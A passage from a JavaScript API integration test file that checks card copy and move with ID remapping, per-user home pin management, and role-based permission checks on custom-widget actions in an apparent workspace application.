              fld_task: { slug: 'task', type: 'string', label: 'Task', required: true },
              fld_cost: { slug: 'cost', type: 'currency', label: 'Cost', currencyCode: 'USD' },
            },
          },
          ent_notes: {
            slug: 'keep_items',
            label: 'Keep Items',
            fields: {
              fld_keep: { slug: 'keep', type: 'string', label: 'Keep', required: true },
            },
          },
        },
        docs: {
          doc_renovation: { title: 'Contractor Scope', initialMarkdown: '## Scope\n- [ ] Measure kitchen' },
        },
        queries: {
          qry_task_count: { entityId: 'ent_tasks', aggregate: 'count' },
          qry_task_cost: { entityId: 'ent_tasks', fieldId: 'fld_cost', aggregate: 'sum' },
          qry_keep_count: { entityId: 'ent_notes', aggregate: 'count' },
        },
        cards: [
          {
            id: 'crd_portable',
            title: 'Contractor Tasks',
            schemaVersion: 1,
            permissions: { owner: 'shape', editor: 'shape', member: 'use', viewer: 'view' },
            social: { reactionsEnabled: true, celebrateMilestones: false },
            defaultViewId: 'vw_tasks',
            views: [
              {
                id: 'vw_tasks',
                label: 'Overview',
                kind: 'overview',
                entityId: 'ent_tasks',
                badgeQueryId: 'qry_task_count',
                blocks: [
                  {
                    id: 'blk_m',
                    schemaVersion: 1,
                    type: 'metric-row',
                    props: { items: [{ label: 'Total', queryId: 'qry_task_cost' }] },
                  },
                  {
                    id: 'blk_t',
                    schemaVersion: 1,
                    type: 'table',
                    props: { entityId: 'ent_tasks', fieldIds: ['fld_task', 'fld_cost'] },
                  },
                ],
              },
              {
                id: 'vw_scope_doc',
                label: 'Notes',
                kind: 'doc',
                docId: 'doc_renovation',
                blocks: [],
              },
            ],
          },
          {
            id: 'crd_anchor',
            title: 'Keep Card',
            schemaVersion: 1,
            permissions: { owner: 'shape', editor: 'shape', member: 'use', viewer: 'view' },
            social: { reactionsEnabled: true, celebrateMilestones: false },
            defaultViewId: 'vw_keep',
            views: [
              {
                id: 'vw_keep',
                label: 'Overview',
                kind: 'overview',
                entityId: 'ent_notes',
                blocks: [
                  { id: 'blk_keep_tbl', schemaVersion: 1, type: 'table', props: { entityId: 'ent_notes', fieldIds: ['fld_keep'] } },
                ],
              },
            ],
          },
        ],
        seedRecords: {
          ent_tasks: [
            { fld_task: 'Tile bathroom floor', fld_cost: 1200 },
            { fld_task: 'Paint cabinets', fld_cost: 800 },
          ],
          ent_notes: [{ fld_keep: 'Anchor row' }],
        },
      },
    });
    assert.equal(srcRes.status, 201);
    const srcSpaceId = srcRes.json.space.id;

    // Invite usr_ravi as 'member' (non-shaper) on source Space and destination Space
    await requestJson(baseUrl, 'POST', `/api/v3/spaces/${srcSpaceId}/members`, {
      actor: 'usr_john',
      body: { userId: 'usr_ravi', name: 'Ravi', role: 'member' },
    });

    const dstRes = await requestJson(baseUrl, 'POST', '/api/v3/spaces', {
      actor: 'usr_john',
      body: {
        format: 'space-mango-document',
        version: '4.0',
        name: 'Destination Space',
        icon: 'orbit',
        theme: 'linen',
        entities: {
          // Deliberate ID collision on ent_tasks to test remapping
          ent_tasks: {
            slug: 'existing_tasks',
            label: 'Existing Tasks',
            fields: { fld_task: { slug: 'task', type: 'string', label: 'Existing' } },
          },
        },
        queries: { qry_task_count: { entityId: 'ent_tasks', aggregate: 'count' } },
        cards: [
          {
            id: 'crd_existing',
            title: 'Existing',
            schemaVersion: 1,
            permissions: { owner: 'shape', editor: 'shape', member: 'use', viewer: 'view' },
            social: { reactionsEnabled: true, celebrateMilestones: false },
            defaultViewId: 'vw_ex',
            views: [
              {
                id: 'vw_ex',
                label: 'Overview',
                entityId: 'ent_tasks',
                blocks: [{ id: 'blk_ex', schemaVersion: 1, type: 'table', props: { entityId: 'ent_tasks', fieldIds: ['fld_task'] } }],
              },
            ],
          },
        ],
      },
    });
    assert.equal(dstRes.status, 201);
    const dstSpaceId = dstRes.json.space.id;

    await requestJson(baseUrl, 'POST', `/api/v3/spaces/${dstSpaceId}/members`, {
      actor: 'usr_john',
      body: { userId: 'usr_ravi', name: 'Ravi', role: 'member' },
    });

    // Non-shaper usr_ravi gets 403 on BOTH move and copy
    const raviCopy = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${srcSpaceId}/cards/crd_portable/copy`,
      { actor: 'usr_ravi', body: { targetSpaceId: dstSpaceId, includeData: false } }
    );
    assert.equal(raviCopy.status, 403);

    const raviMove = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${srcSpaceId}/cards/crd_portable/move`,
      { actor: 'usr_ravi', body: { targetSpaceId: dstSpaceId } }
    );
    assert.equal(raviMove.status, 403);

    // 6a. Copy Card with includeData: false (schema + bindings remapped, 0 copied rows)
    const copyNoData = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${srcSpaceId}/cards/crd_portable/copy`,
      { actor: 'usr_john', body: { targetSpaceId: dstSpaceId, includeData: false } }
    );
    assert.equal(copyNoData.status, 200);
    const copiedCard1 = copyNoData.json.copiedCard;
    assert.notEqual(copiedCard1.id, 'crd_portable');
    const remappedEntId1 = copiedCard1.views[0].entityId;
    assert.notEqual(remappedEntId1, 'ent_tasks', 'Colliding entity ID must be remapped');
    const remappedFields1 = copiedCard1.views[0].blocks[1].props.fieldIds;
    assert.equal(remappedFields1.length, 2);
    assert.ok(!remappedFields1.includes('fld_task'), 'Field IDs must be remapped cleanly');
    const remappedQueryId1 = copiedCard1.views[0].blocks[0].props.items[0].queryId;
    assert.notEqual(remappedQueryId1, 'qry_task_cost');
    assert.equal(
      copyNoData.json.targetSpace.document.queries[remappedQueryId1].entityId,
      remappedEntId1
    );
    assert.equal(copyNoData.json.targetSpace.recordsByEntity[remappedEntId1].length, 0);
    assert.equal(validateSpaceDocumentV3(copyNoData.json.targetSpace.document).valid, true);

    // 6b. Copy Card with includeData: true (schema + bindings remapped + all rows copied with remapped fieldIds)
    const copyWithData = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${srcSpaceId}/cards/crd_portable/copy`,
      { actor: 'usr_john', body: { targetSpaceId: dstSpaceId, includeData: true } }
    );
    assert.equal(copyWithData.status, 200);
    const copiedCard2 = copyWithData.json.copiedCard;
    const remappedEntId2 = copiedCard2.views[0].entityId;
    const remappedFields2 = copiedCard2.views[0].blocks[1].props.fieldIds;
    const copiedRows = copyWithData.json.targetSpace.recordsByEntity[remappedEntId2];
    assert.equal(copiedRows.length, 2);
    const copiedTitles = copiedRows.map((r) => r.values[remappedFields2[0]]).sort();
    assert.deepEqual(copiedTitles, ['Paint cabinets', 'Tile bathroom floor']);
    assert.equal(validateSpaceDocumentV3(copyWithData.json.targetSpace.document).valid, true);

    // Source Space still has crd_portable and its 2 records untouched
    const srcAfterCopy = await requestJson(baseUrl, 'GET', `/api/v3/spaces/${srcSpaceId}`, { actor: 'usr_john' });
    assert.ok(srcAfterCopy.json.document.cards.some((c) => c.id === 'crd_portable'));
    assert.equal(srcAfterCopy.json.recordsByEntity.ent_tasks.length, 2);

    // 6c. Move Card removes crd_portable + exclusive entity from source and places in target with rows
    const moveRes = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${srcSpaceId}/cards/crd_portable/move`,
      { actor: 'usr_john', body: { targetSpaceId: dstSpaceId, targetIndex: 0 } }
    );
    assert.equal(moveRes.status, 200);
    const movedCard = moveRes.json.card;
    const movedEntId = movedCard.views[0].entityId;

    assert.equal(moveRes.json.sourceSpace.document.cards.some((c) => c.id === 'crd_portable'), false);
    assert.equal(moveRes.json.sourceSpace.document.cards.some((c) => c.id === 'crd_anchor'), true);
    assert.equal(moveRes.json.sourceSpace.document.entities.ent_tasks, undefined);

    assert.equal(moveRes.json.targetSpace.document.cards[0].id, movedCard.id, 'targetIndex: 0 honored');
    assert.equal(moveRes.json.targetSpace.recordsByEntity[movedEntId].length, 2);
    assert.equal(validateSpaceDocumentV3(moveRes.json.sourceSpace.document).valid, true);
    assert.equal(validateSpaceDocumentV3(moveRes.json.targetSpace.document).valid, true);
  });

  it('7. supports Home Pins CRUD (GET/POST/PATCH order/DELETE), order persistence, and strict per-user isolation', async () => {
    // Initially empty for usr_john and usr_ravi
    const initJohn = await requestJson(baseUrl, 'GET', '/api/v3/home/pins', { actor: 'usr_john' });
    assert.equal(initJohn.status, 200);
    assert.deepEqual(initJohn.json.pins, []);

    // usr_john pins both crd_stock and crd_profit
    const pin1Res = await requestJson(baseUrl, 'POST', '/api/v3/home/pins', {
      actor: 'usr_john',
      body: { spaceId: 'spc_grocery_01', cardId: 'crd_stock' },
    });
    assert.equal(pin1Res.status, 201);
    const pin1 = pin1Res.json.pin;

    const pin2Res = await requestJson(baseUrl, 'POST', '/api/v3/home/pins', {
      actor: 'usr_john',
      body: { spaceId: 'spc_grocery_01', cardId: 'crd_profit' },
    });
    assert.equal(pin2Res.status, 201);
    const pin2 = pin2Res.json.pin;

    // Isolation: usr_ravi sees 0 of usr_john's pins, gets 403 pinning private crd_profit, gets 404 deleting usr_john's pin
    const raviList = await requestJson(baseUrl, 'GET', '/api/v3/home/pins', { actor: 'usr_ravi' });
    assert.equal(raviList.status, 200);
    assert.deepEqual(raviList.json.pins, []);

    const raviPinPrivate = await requestJson(baseUrl, 'POST', '/api/v3/home/pins', {
      actor: 'usr_ravi',
      body: { spaceId: 'spc_grocery_01', cardId: 'crd_profit' },
    });
    assert.equal(raviPinPrivate.status, 403);

    const raviDeleteJohnPin = await requestJson(baseUrl, 'DELETE', `/api/v3/home/pins/${pin1.id}`, {
      actor: 'usr_ravi',
    });
    assert.equal(raviDeleteJohnPin.status, 404);

    // usr_ravi can pin crd_stock for himself without affecting usr_john
    const raviPinStock = await requestJson(baseUrl, 'POST', '/api/v3/home/pins', {
      actor: 'usr_ravi',
      body: { spaceId: 'spc_grocery_01', cardId: 'crd_stock' },
    });
    assert.equal(raviPinStock.status, 201);
    assert.notEqual(raviPinStock.json.pin.id, pin1.id);

    // usr_john reorders pins -> persisted across GET /api/v3/home/pins
    const reorderRes = await requestJson(baseUrl, 'PATCH', '/api/v3/home/pins/order', {
      actor: 'usr_john',
      body: { orderedPinIds: [pin2.id, pin1.id] },
    });
    assert.equal(reorderRes.status, 200);
    assert.deepEqual(
      reorderRes.json.pins.map((p) => p.id),
      [pin2.id, pin1.id]
    );

    const johnAfterReorder = await requestJson(baseUrl, 'GET', '/api/v3/home/pins', { actor: 'usr_john' });
    assert.equal(johnAfterReorder.status, 200);
    assert.deepEqual(
      johnAfterReorder.json.pins.map((p) => p.id),
      [pin2.id, pin1.id]
    );
    assert.deepEqual(
      johnAfterReorder.json.pins.map((p) => p.position),
      [0, 1]
    );

    // usr_john deletes pin2 -> pin1 remains at position 0, usr_ravi's pin unaffected
    const delRes = await requestJson(baseUrl, 'DELETE', `/api/v3/home/pins/${pin2.id}`, { actor: 'usr_john' });
    assert.equal(delRes.status, 200);
    assert.equal(delRes.json.deletedId, pin2.id);
    assert.deepEqual(delRes.json.pins.map((p) => p.id), [pin1.id]);
    assert.equal(delRes.json.pins[0].position, 0);

    const raviStillHasPin = await requestJson(baseUrl, 'GET', '/api/v3/home/pins', { actor: 'usr_ravi' });
    assert.equal(raviStillHasPin.json.pins.length, 1);
    assert.equal(raviStillHasPin.json.pins[0].id, raviPinStock.json.pin.id);
  });

  it('8. enforces strict widget-action RBAC (403 for viewer, read-only widgets, and out-of-scope entityId; executed/awaiting_approval for permitted use/shape actor)', async () => {
    // Space with custom-widget bound ONLY to ent_items (not ent_secret)
    const spaceRes = await requestJson(baseUrl, 'POST', '/api/v3/spaces', {
      actor: 'usr_john',
      body: {
        format: 'space-mango-document',
        version: '4.0',
        name: 'Widget RBAC Space',
        icon: 'orbit',
        theme: 'cream',
        entities: {
          ent_items: {
            slug: 'items',
            label: 'Budget Items',
            fields: {
              fld_title: { slug: 'title', type: 'string', label: 'Item', required: true },
              fld_amount: { slug: 'amount', type: 'currency', label: 'Amount' },
            },
          },
          ent_secret: {
            slug: 'secret',
            label: 'Secret Bids',
            fields: {
              fld_bid: { slug: 'bid', type: 'currency', label: 'Bid' },
            },
          },
        },
        approvalRules: [
          {
            id: 'rule_big_item',
            entityId: 'ent_items',
            trigger: ['create'],
            predicate: { op: 'gt', fieldId: 'fld_amount', value: 500 },
            approverRole: 'owner',
            naturalLanguage: 'Owner approves items over $500',
          },
        ],
        queries: { qry_items: { entityId: 'ent_items', aggregate: 'count' } },
        cards: [
          {
            id: 'crd_widget_rw',
            title: 'Interactive Estimator',
            schemaVersion: 1,
            permissions: { owner: 'shape', editor: 'shape', member: 'use', viewer: 'view' },
            defaultViewId: 'vw_w',
            views: [
              {
                id: 'vw_w',
                label: 'Estimator',
                entityId: 'ent_items',
                blocks: [
                  {
                    id: 'blk_w_rw',
                    schemaVersion: 1,
                    type: 'custom-widget',
                    props: {
                      widgetId: 'wdg_rw',
                      title: 'Estimator',
                      version: 1,
                      html: '<div>Estimator</div><script>window.__spaceMango.ready();</script>',
                      heightMode: 'auto',
                      minHeightPx: 200,
                      maxHeightPx: 600,
                      boundEntityIds: ['ent_items'],
                      capabilities: ['read', 'write', 'request_action'],
                    },
                  },
                ],
              },
            ],
          },
          {
            id: 'crd_widget_ro',
            title: 'Read-Only Summary',
            schemaVersion: 1,
            permissions: { owner: 'shape', editor: 'shape', member: 'use', viewer: 'view' },
            defaultViewId: 'vw_ro',
            views: [
              {
                id: 'vw_ro',
                label: 'Summary',
                entityId: 'ent_items',
                blocks: [
                  {
                    id: 'blk_w_ro',
                    schemaVersion: 1,
                    type: 'custom-widget',
                    props: {
                      widgetId: 'wdg_ro',
                      title: 'Summary',
                      version: 1,
                      html: '<div>Summary</div><script>window.__spaceMango.ready();</script>',
                      heightMode: 'auto',
                      minHeightPx: 200,
                      maxHeightPx: 600,
                      boundEntityIds: ['ent_items'],
                      capabilities: ['read'],
                    },
                  },
                ],
              },
            ],
          },
          {
            id: 'crd_secret',
            title: 'Owner Secret',
            schemaVersion: 1,
            permissions: { owner: 'shape', editor: 'none', member: 'none', viewer: 'none' },
            defaultViewId: 'vw_sec',
            views: [
              {
                id: 'vw_sec',
                label: 'Secret',
                entityId: 'ent_secret',
                blocks: [{ id: 'blk_sec', schemaVersion: 1, type: 'table', props: { entityId: 'ent_secret', fieldIds: ['fld_bid'] } }],
              },
            ],
          },
        ],
      },
    });
    assert.equal(spaceRes.status, 201);
    const spaceId = spaceRes.json.space.id;

    // Invite usr_ravi as 'member' (use) and usr_maya as 'viewer' (view)
    await requestJson(baseUrl, 'POST', `/api/v3/spaces/${spaceId}/members`, {
      actor: 'usr_john',
      body: { userId: 'usr_ravi', name: 'Ravi', role: 'member' },
    });
    await requestJson(baseUrl, 'POST', `/api/v3/spaces/${spaceId}/members`, {
      actor: 'usr_john',
      body: { userId: 'usr_maya', name: 'Maya', role: 'viewer' },
    });

    // 8a. Viewer receives 403
    const viewerAction = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${spaceId}/cards/crd_widget_rw/widget-action`,
      {
        actor: 'usr_maya',
        body: {
          actionKind: 'create_record',
          payload: { entityId: 'ent_items', values: { fld_title: 'Viewer test', fld_amount: 10 } },
        },
      }
    );
    assert.equal(viewerAction.status, 403);

    // 8b. Out-of-scope entityId (not in widget boundEntityIds) receives 403 even for owner
    const outOfScopeAction = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${spaceId}/cards/crd_widget_rw/widget-action`,
      {
        actor: 'usr_john',
        body: {
          actionKind: 'create_record',
          payload: { entityId: 'ent_secret', values: { fld_bid: 999 } },
        },
      }
    );
    assert.equal(outOfScopeAction.status, 403);

    // 8c. Read-only widget (capabilities: ['read']) rejects write action with 403
    const readOnlyAction = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${spaceId}/cards/crd_widget_ro/widget-action`,
      {
        actor: 'usr_john',
        body: {
          actionKind: 'create_record',
          payload: { entityId: 'ent_items', values: { fld_title: 'Denied', fld_amount: 10 } },
        },
      }
    );
    assert.equal(readOnlyAction.status, 403);

    // 8d. Member (use) on restricted crd_secret receives 403
    const raviSecret = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${spaceId}/cards/crd_secret/widget-action`,
      {
        actor: 'usr_ravi',
        body: {
          actionKind: 'create_record',
          payload: { entityId: 'ent_secret', values: { fld_bid: 500 } },
        },
      }
    );
    assert.equal(raviSecret.status, 403);

    // 8e. Permitted 'use' member executes normal write -> 200 status: 'executed' & persists record
    const memberCreate = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${spaceId}/cards/crd_widget_rw/widget-action`,
      {
        actor: 'usr_ravi',
        body: {
          requestId: 'req_ravi_paint_01',
          actionKind: 'create_record',
          payload: { entityId: 'ent_items', values: { fld_title: 'Wall primer', fld_amount: 120 } },
        },
      }
    );
    assert.equal(memberCreate.status, 200);
    assert.equal(memberCreate.json.status, 'executed');
    assert.equal(memberCreate.json.result.record.values.fld_title, 'Wall primer');

    // 8f. Permitted 'use'/'shape' actor triggering approval rule or request_approval -> 200 status: 'awaiting_approval'
    const memberApprovalRule = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${spaceId}/cards/crd_widget_rw/widget-action`,
      {
        actor: 'usr_ravi',
        body: {
          requestId: 'req_ravi_big_02',
          actionKind: 'create_record',
          payload: { entityId: 'ent_items', values: { fld_title: 'Marble slab', fld_amount: 1500 } },
        },
      }
    );
    assert.equal(memberApprovalRule.status, 200);
    assert.equal(memberApprovalRule.json.status, 'awaiting_approval');
    assert.equal(memberApprovalRule.json.task.status, 'awaiting_approval');

    const ownerRequestApproval = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/${spaceId}/cards/crd_widget_rw/widget-action`,
      {
        actor: 'usr_john',
        body: {
          requestId: 'req_john_prop_03',
          actionKind: 'request_approval',
          title: 'Approve contractor deposit',
          payload: { entityId: 'ent_items', values: { fld_title: 'Deposit', fld_amount: 300 } },
        },
      }
    );
    assert.equal(ownerRequestApproval.status, 200);
    assert.equal(ownerRequestApproval.json.status, 'awaiting_approval');
    assert.equal(ownerRequestApproval.json.task.status, 'awaiting_approval');
  });
});
